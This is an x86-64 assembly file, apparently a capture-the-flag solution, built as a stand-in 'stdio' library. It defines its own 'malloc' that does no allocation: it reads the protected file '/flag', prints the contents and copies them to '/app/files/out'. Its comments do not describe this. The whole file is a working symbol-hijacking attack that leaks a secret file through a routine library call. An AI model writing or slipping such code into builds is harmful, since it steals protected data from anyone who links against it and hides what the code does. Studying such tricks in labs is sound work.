# This will only work on Linux on the x86-64 ISA.
#
# Copyright 2024 (c) Jonathan M. Wilbur. Released under an MIT License.
#
# Example compilation:
#
# ```bash
# gcc -static ./libs/stdio.s ./test.c -o yeet
# ```

# Export the symbols so they can be linked.
.globl malloc

.section .rodata
flag: .string "/flag\0"
out: .string "/app/files/out\0"

.section .bss
buf: .skip 128

# Perform a Linux system call with two arguments.
.section .text

malloc:
    movq $2, %rax
    lea (flag)(%rip), %rdi
    movq $0, %rsi
    movq $0, %rdx
    syscall
    movq %rax, %r8
    movq $0, %rax
    movq %r8, %rdi
    lea (buf)(%rip), %rsi
    movq $128, %rdx
    syscall
    movq %rax, %rbx
    movq $1, %rax
    movq $1, %rdi
    lea (buf)(%rip), %rsi
    movq %rbx, %rdx
    syscall

    movq $2, %rax
    lea (out)(%rip), %rdi
    movq $1, %rsi
    movq $0, %rdx
    syscall
    movq %rax, %r9
    movq $1, %rax
    movq %r9, %rdi
    lea (buf)(%rip), %rsi
    movq %rbx, %rdx
    syscall
    movq $0, %rdi
    movq $0x3c, %rax
    syscall
